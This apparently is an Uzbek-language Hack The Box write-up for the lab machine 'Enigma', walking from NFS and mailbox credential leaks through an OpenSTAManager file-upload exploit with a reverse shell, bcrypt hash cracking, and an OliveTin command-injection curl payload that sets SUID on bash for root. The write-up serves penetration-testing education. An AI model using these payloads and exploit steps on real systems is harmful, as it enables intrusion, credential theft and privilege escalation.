# Enigma.htb

Linux, Easy

## **1. Machine haqida**

| Ma'lumot | Qiymat |
| --- | --- |
| Machine | Enigma |
| Platform | Hack The Box |
| OS | Linux |
| Initial Access | OpenSTAManager |
| Initial Access CVE | CVE-2026-38751 |
| Privilege Escalation | OliveTin Command Injection |
| Initial User | www-data |
| User | haris |
| Root | root |

## **2. Attack Path — umumiy yo‘l**

```
Nmap Enumeration
       |
       v
NFS Share Enumeration
       |
       v
New_Employee_Access.pdf
       |
       v
Kevin Webmail Credentials
       |
       v
Roundcube Mailbox
       |
       v
OpenSTAManager Admin Credentials
       |
       v
CVE-2026-38751
       |
       v
www-data Shell
       |
       v
Database Credentials
       |
       v
Bcrypt Hash Extraction
       |
       v
Hash Cracking
       |
       v
haris User
       |
       v
OliveTin on Port 1337
       |
       v
Command Injection
       |
       v
SUID Bash
       |
       v
Root
```

## **3. Reconnaissance — Enumeration**

Birinchi bosqichda target mashinada ochiq portlar va ishlayotgan servislarni aniqlaymiz.

**Nmap scan:**

```
nmap -sV -sC -T5 TARGET_IP
```

Parametrlar:

- `-sV` — servislarning versiyalarini aniqlaydi.
- `-sC` — standart NSE skriptlarini ishga tushiradi.
- `-T5` — skanerlash tezligini oshiradi.
- `TARGET_IP` — HTB tomonidan berilgan target IP.

Aniqlangan portlar:

| Port | Service | Vazifasi |
| --- | --- | --- |
| 22 | SSH | Masofaviy terminal |
| 80 | HTTP | Web server |
| 110 | POP3 | Email olish |
| 111 | RPCbind | RPC servislarini aniqlash |
| 143 | IMAP | Email bilan ishlash |
| 993 | IMAPS | Shifrlangan IMAP |
| 995 | POP3S | Shifrlangan POP3 |
| 2049 | NFS | Network File System |

Bu yerda eng muhim servis — NFS.

NFS orqali serverdagi fayllar boshqa mashinaga mount qilinishi mumkin. Shu sababli undan ma'lumot olish imkoniyatini tekshiramiz.

## **4. NFS Enumeration**

**1. NFS exportlarni tekshirish:**

```
showmount -e TARGET_IP
```

Natija:

```
Export list for TARGET_IP:
/srv/nfs/onboarding *
```

Bu nimani anglatadi?

- `/srv/nfs/onboarding` — serverdagi export qilingan papka.
- `*` — barcha hostlarga ulanishga ruxsat berilgan.

Demak, ushbu papkani o‘z Kali mashinamizga mount qilib ko‘rishimiz mumkin.

**2. Mount qilish:**

```
sudo mkdir -p /mnt/onboarding
```

Mount:

```
sudo mount -t nfs TARGET_IP:/srv/nfs/onboarding /mnt/onboarding -o ro,nolock
```

Parametrlar:

- `-t nfs` — NFS filesystem ishlatiladi.
- `ro` — faqat o‘qish rejimi.
- `nolock` — NFS locking mexanizmini o‘chirish.

Fayllarni ko‘ramiz:

```
ls -la /mnt/onboarding
```

Natija:

```
New_Employee_Access.pdf
```

Bu PDF yangi xodim uchun tayyorlangan onboarding hujjati.

**3. PDF ichidagi ma'lumotlarni o‘qish:**

```
cp /mnt/onboarding/New_Employee_Access.pdf .
pdftotext New_Employee_Access.pdf -
```

Hujjat ichidan quyidagi ma'lumotlar topiladi:

```
Employee: Kevin Mitchell
URL: http://mail001.enigma.htb
Username: kevin
Password: <webmail_password>
```

**Xulosa:**

NFS orqali birinchi login ma'lumotlarini topdik. Endi bu credential'larni email servisida tekshiramiz.

## **5. Virtual Host qo‘shish**

`mail001.enigma.htb` DNS orqali topilmasligi mumkin. Shuning uchun `/etc/hosts` fayliga qo‘shamiz.

```
echo "TARGET_IP enigma.htb mail001.enigma.htb support_001.enigma.htb" | sudo tee -a /etc/hosts
```

Bu orqali uchta hostname ham target IP manziliga yo‘naltiriladi.

## **6. Email Enumeration — IMAP**

Nmap natijasida 993-portda IMAPS ishlayotganini ko‘rdik.

IMAPS orqali Kevin akkauntiga ulanib, email xabarlarini o‘qishimiz mumkin.

**Ulanish:**

```
openssl s_client -connect enigma.htb:993 -crlf
```

IMAP login:

```
a login kevin <webmail_password>
```

Inbox'ni tanlash:

```
a select INBOX
```

Birinchi xabarni o‘qish:

```
a fetch 1 (BODY[])
```

Natijada Kevin'ga Sarah tomonidan yuborilgan welcome email topiladi.

Xabarda boshqa xodim va uning login ma'lumotlari haqida ma'lumot beriladi.

Bu yerda muhim jihat: email servisining o‘zi zaif bo‘lishi shart emas. U bizga boshqa servisga kirish uchun kerakli ma'lumotlarni berishi mumkin.

## **7. Roundcube Enumeration**

Webmail interfeysining qaysi dastur ekanini aniqlaymiz:

```
whatweb http://mail001.enigma.htb
```

Natijada **Roundcube Webmail** aniqlanadi.

Kevin credential'lari bilan web interfeysga kiramiz.

Version'ni tekshirish:

```
Settings → About
```

Maqolada aniqlangan versiya:

```
Roundcube 1.6.16
```

Bu versiyada ko‘rib chiqilgan mashhur zaifliklar allaqachon tuzatilgan. Shuning uchun Roundcube'dan exploit qidirish o‘rniga email xabarlarini o‘rganamiz.

**IT Support tomonidan Sarah'ga yuborilgan xabarni topamiz.**

Xabarda quyidagilar mavjud:

```
URL: http://support_001.enigma.htb
Username: admin
Password: <support_admin_password>
```

Bu bizga keyingi web application'ga kirish imkonini beradi.

## **8. OpenSTAManager Enumeration**

Web application'ni tekshiramiz:

```
whatweb http://support_001.enigma.htb
```

Natijada OpenSTAManager aniqlanadi.

Admin credential'lari bilan tizimga kiramiz va versiyasini tekshiramiz.

```
OpenSTAManager 2.9.8
```

Bu versiya uchun CVE-2026-38751 zaifligi mavjud.

### **CVE-2026-38751 — Arbitrary File Upload**

**Zaiflik nimada?**

OpenSTAManager modul yangilash funksiyasida yuklangan ZIP fayllarni yetarlicha tekshirmaydi.

Natijada autentifikatsiyadan o'tgan administrator maxsus tayyorlangan ZIP modul yuklashi mumkin. ZIP ichidagi PHP fayl serverga chiqariladi va web server orqali ishga tushirilishi mumkin.

Hujum zanjiri:

```
Admin Login
    |
    v
Module Update
    |
    v
Malicious ZIP Upload
    |
    v
PHP File Extraction
    |
    v
PHP Code Execution
    |
    v
www-data Shell
```

### **Exploit**

Exploit repository:

[GitHub — CVE-2026-38751](https://github.com/Why-Shell/CVE-2026-38751?utm_source=chatgpt.com)

Exploit uchun Kali'da listener ishga tushiramiz:

```
nc -lvnp 4444
```

Exploit'ni ishga tushirish:

```
python3 exploit.py \
-u http://support_001.enigma.htb/ \
-U admin \
-P '<support_admin_password>' \
--lhost <KALI_IP> \
--lport 4444
```

Parametrlar:

- `-u` — target web application URL.
- `-U` — OpenSTAManager username.
- `-P` — OpenSTAManager password.
- `--lhost` — Kali IP manzili.
- `--lport` — listener porti.

Exploit autentifikatsiyadan o'tadi, maxsus ZIP yaratadi, uni modul yangilash endpointiga yuboradi va reverse shell olishga harakat qiladi.

Listener'da shell kelgach:

```
whoami
```

Natija:

```
www-data
```

Demak, web server foydalanuvchisi sifatida shell oldik.

## **9. Shell'ni interaktiv qilish**

Reverse shell odatda to'liq terminal imkoniyatlariga ega bo'lmaydi.

PTY yaratamiz:

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

**PTY nima?**

PTY — Pseudo Terminal. U oddiy reverse shell'ga terminal xususiyatlarini beradi.

Masalan, terminal bilan ishlash va interaktiv buyruqlarni bajarish qulaylashadi.

## **10. Database Credentials olish**

Endi OpenSTAManager konfiguratsiya faylini tekshiramiz.

```
cat /var/www/html/openstamanager/config.inc.php
```

Fayl ichidan database ma'lumotlarini topamiz:

```
$db_username = 'brollin';
$db_password = '<db_password>';
$db_name = 'openstamanager';
```

Bu ma'lumotlar MySQL database'ga ulanish uchun kerak.

**Nima uchun bu muhim?**

Web application database bilan ishlashi uchun uning login va parolini konfiguratsiyada saqlaydi. Agar web server foydalanuvchisi ushbu faylni o'qiy olsa, database credential'larini ham olishi mumkin.

## **11. Database Enumeration**

Endi MySQL'ga ulanamiz:

```
mysql -u brollin -p openstamanager
```

Parol so'ralganda konfiguratsiyadan topilgan parolni kiritamiz.

Jadvallarni tekshirish:

```
SHOW TABLES;
```

Foydalanuvchilar jadvali:

```
DESCRIBE zz_users;
```

Ushbu mashinada jadval ustunlari orasida:

- `id`
- `username`
- `password`
- `email`
- `enabled`

mavjud.

**Eslatma:** Ayrim write-up'larda `login` ustuni ishlatilgan bo'lishi mumkin. Bu mashinada ustun nomi `username`.

Kerakli ma'lumotlarni chiqaramiz:

```
SELECT id, username, password FROM zz_users;
```

Yoki terminaldan:

```
mysql -u brollin -p openstamanager \
-e 'SELECT id, username, password FROM zz_users\G'
```

Natijada `admin` va `haris` foydalanuvchilari hamda ularning password hash'lari chiqadi.

## **12. Hash Cracking**

Database'dan olingan hash'lar bcrypt formatida:

```
$2y$...
```

Bcrypt — parolni hash qilish algoritmi. Bu hash'ni oddiy Base64 yoki boshqa kodlash kabi decode qilib bo'lmaydi. Password guessing orqali mos parol topishga harakat qilinadi.

Hashcat yordamida tekshiramiz.

Avval `haris` hash'ini `haris.hash` fayliga joylaymiz.

```
nano haris.hash
```

Hashcat:

```
hashcat -m 3200 haris.hash /usr/share/wordlists/rockyou.txt
```

Parametrlar:

- `-m 3200` — bcrypt hash mode.
- `haris.hash` — hash saqlangan fayl.
- `rockyou.txt` — parollar lug'ati.

Natijada hash ochiladi va `haris` uchun parol topiladi.

**Nima uchun aynan haris?**

Target mashinasida quyidagi home directory'lar mavjud:

```
ls /home
```

Natija:

```
haris
it
kevin
sarah
```

`haris` database foydalanuvchisi real Linux foydalanuvchisiga ham mos keladi.

## **13. Haris foydalanuvchisiga o'tish**

Topilgan parol bilan:

```
su haris
```

Identity'ni tekshiramiz:

```
whoami
id
```

Natija:

```
haris
```

User flag:

```
cat /home/haris/user.txt
```

User Flag

Shu bilan user bosqichi tugadi. Endi root huquqiga o'tish yo'lini izlaymiz.

## **14. Privilege Escalation — Root Enumeration**

Privilege escalation — oddiy foydalanuvchi huquqidan yuqori huquqqa, masalan root'ga o'tish jarayoni.

Birinchi navbatda root huquqida ishlayotgan jarayonlarni tekshiramiz:

```
ps aux | grep -i root
```

Natijada quyidagi process e'tiborni tortadi:

```
/usr/local/bin/OliveTin
```

Bu OliveTin dasturi.

**OliveTin nima?**

OliveTin — web interfeys orqali oldindan belgilangan Linux komandalarini ishga tushirishga imkon beradigan dastur.

Eng muhim jihat: bu mashinada OliveTin `root` foydalanuvchisi nomidan ishlayapti.

Demak, undagi zaif action orqali root huquqida komanda bajarilishi mumkin.

## **15. OliveTin Portini aniqlash**

Ishlayotgan portlarni tekshiramiz:

```
ss -tlnp
```

Natija:

```
LISTEN 0 4096 127.0.0.1:1337 0.0.0.0:*
```

Bu nimani anglatadi?

- `127.0.0.1` — faqat localhost orqali ulanish mumkin.
- `1337` — OliveTin tinglayotgan port.
- Tashqi Nmap scan'da ko'rinmasligi sababi — port faqat localhost'ga bog'langan.

Bu servisga target mashinasining ichidan murojaat qilishimiz mumkin.

## **16. OliveTin Configuration Enumeration**

Konfiguratsiya faylini ko'ramiz:

```
cat /etc/OliveTin/config.yaml
```

Faylda quyidagi action mavjud:

```
- title: Backup Database
  id: backup_database
  shell: "mysqldump -u {{ db_user }} -p'{{ db_pass }}' {{ db_name }} > /opt/backups/backup.sql"
  arguments:
    - name: db_user
      type: ascii_identifier
    - name: db_pass
      type: password
    - name: db_name
      type: ascii_identifier
```

Shuningdek, konfiguratsiyada:

```
authRequireGuestsToLogin: false
```

mavjud.

### **Konfiguratsiyani tahlil qilish**

**1.** `title`

```
title: Backup Database
```

Web interfeysda action nomi.

**2.** `id`

```
id: backup_database
```

API orqali action'ni chaqirish uchun ishlatiladigan ID.

**3.** `shell`

```
shell: "mysqldump -u {{ db_user }} -p'{{ db_pass }}' {{ db_name }} > /opt/backups/backup.sql"
```

Bu yerda OliveTin foydalanuvchi kiritgan qiymatlarni shell komandaga joylashtiradi.

**4.** `arguments`

Action uchta argument qabul qiladi:

| Argument | Vazifasi | Type |
| --- | --- | --- |
| db_user | Database username | ascii_identifier |
| db_pass | Database password | password |
| db_name | Database nomi | ascii_identifier |

Muammo `db_pass` argumentida.

`password` tipi maxsus belgilarni ham qabul qilishi mumkin. Uning qiymati esa shell komandada single quote ichiga joylashtirilgan.

Agar qiymat shell uchun xavfsiz tarzda escape qilinmasa, foydalanuvchi kiritgan ma'lumot komandani o'zgartirishi mumkin.

### **CVE-2026-27626**

Bu OliveTin'dagi command injection zaifligi bilan bog'liq.

Asosiy muammo:

```
Untrusted Input
       |
       v
Shell Command
       |
       v
Insufficient Validation
       |
       v
Command Injection
```

Yana bir muhim jihat: `authRequireGuestsToLogin: false` bo'lgani sababli guest foydalanuvchilar uchun login talab qilinmaydi.

Shu sababli localhost'dan API'ga so'rov yuborish mumkin.

## **17. OliveTin Version va API Schema**

Dastur versiyasini tekshiramiz:

```
/usr/local/bin/OliveTin --version
```

Natija:

```
version="3000.10.0"
```

Bu yerda versiyani bilish muhim, chunki API parametrlari versiyaga qarab farq qilishi mumkin.

Ushbu versiyada action'ni chaqirish uchun `bindingId` ishlatiladi.

## **18. Root Privilege Escalation**

Endi `Backup Database` action'ining `db_pass` argumentidagi command injection muammosidan foydalanamiz.

HTB laboratoriyasidagi target ichida bajariladigan API so'rovi:

```
curl -s http://127.0.0.1:1337/api/StartAction --json '{"bindingId":"backup_database","arguments":[{"name":"db_user","value":"backup_svc"},{"name":"db_name","value":"production"},{"name":"db_pass","value":"x'"'"'; chmod +s /bin/bash #"}]}'
```

### **Buyruqni tushunish**

**1. API endpoint**

```
http://127.0.0.1:1337/api/StartAction
```

OliveTin'ga action ishga tushirish so'rovi yuboriladi.

**2. Action ID**

```
"bindingId":"backup_database"
```

`Backup Database` action'ini tanlaydi.

**3. Argumentlar**

```
{"name":"db_user","value":"backup_svc"}
{"name":"db_name","value":"production"}
```

Database username va nomini beradi.

**4. Eng muhim argument**

```
db_pass
```

Uning qiymatida shell command injection amalga oshiriladi.

Payload quyidagi komandani ishga tushirishga mo'ljallangan:

```
chmod +s /bin/bash
```

Bu nima qiladi?

- `chmod` — fayl ruxsatlarini o'zgartiradi.
- `+s` — SUID bitini o'rnatadi.
- `/bin/bash` — Bash dasturi.

OliveTin root sifatida ishlayotgani uchun bu komanda ham root huquqida bajariladi.

Natijada `/bin/bash` SUID root bo'ladi.

### **SUID nima?**

SUID — executable fayl ishga tushirilganda fayl egasining effective UID huquqidan foydalanish imkonini beradigan permission bit.

Agar `/bin/bash` egasi root bo'lsa, SUID yordamida effective UID root bo'lishi mumkin.

## **19. Root Shell olish**

SUID o'rnatilganini tekshiramiz:

```
ls -la /bin/bash
```

Kutiladigan natija:

```
-rwsr-xr-x 1 root root ... /bin/bash
```

Bu yerda `rws` ichidagi `s` — SUID o'rnatilganini bildiradi.

Endi:

```
/bin/bash -p
```

`-p` nima uchun kerak?

Bash odatda privilege dropping mexanizmidan foydalanishi mumkin. `-p` esa elevated effective UID'ni saqlab qolishga yordam beradi.

Tekshiramiz:

```
id
```

Kutiladigan natija:

```
uid=1000(haris) gid=1000(haris) euid=0(root)
```

Bu yerda:

- `uid=1000` — haqiqiy foydalanuvchi haris.
- `euid=0` — effective UID root.

Demak, root huquqiga erishdik.

Root Access

Root flag:

```
cat /root/root.txt
```

## **20. Machine'dan olingan saboqlar**

### **1. NFS Enumeration muhim**

NFS orqali ochiq qoldirilgan fayllar maxfiy ma'lumotlarni oshkor qilishi mumkin.

### **2. Credential Reuse**

Bir servisdan topilgan credential boshqa servisda yoki Linux foydalanuvchisida ham ishlashi mumkin.

Bu mashinada credential'lar ketma-ketligi:

```
NFS
 |
 v
Webmail Credentials
 |
 v
OpenSTAManager Credentials
 |
 v
Database Credentials
 |
 v
Haris Password
```

### **3. Version Fingerprinting**

Har bir dastur versiyasini aniqlash muhim.

Versiyani bilish orqali:

- Zaiflik mavjudligini aniqlash.
- Qaysi exploit mos kelishini bilish.
- Yangilangan va zaif bo'lmagan servislarni chiqarib tashlash mumkin.

### **4. Configuration Files Enumeration**

Quyidagi fayllar ko'pincha muhim ma'lumotlarni saqlaydi:

```
config.inc.php
config.yaml
.env
```

Ular ichida database credential'lari, API sozlamalari va boshqa maxfiy ma'lumotlar bo'lishi mumkin.

### **5. Privileged Services xavfsizligi**

Root huquqida ishlaydigan servis foydalanuvchi input'ini tekshirmasdan shell komandaga qo'shmasligi kerak.

OliveTin'dagi asosiy xato ham shu edi.

### **6. SUID Enumeration**

Linux'da SUID fayllarni aniqlash privilege escalation tekshiruvining muhim qismidir.

## **21. Yakuniy Attack Chain**

| Bosqich | Natija |
| --- | --- |
| Nmap | Ochiq portlar aniqlandi |
| NFS | Onboarding PDF topildi |
| IMAPS | Kevin mailbox'iga kirildi |
| Roundcube | Support portal credential'lari topildi |
| OpenSTAManager | CVE-2026-38751 orqali foothold |
| www-data | Initial shell |
| MySQL | Haris bcrypt hash olindi |
| Hashcat | Haris paroli topildi |
| su haris | User access |
| OliveTin | Root service aniqlandi |
| Command Injection | SUID Bash yaratildi |
| Bash -p | Root access |

**Machine yakunlandi: User va Root flag olindi.**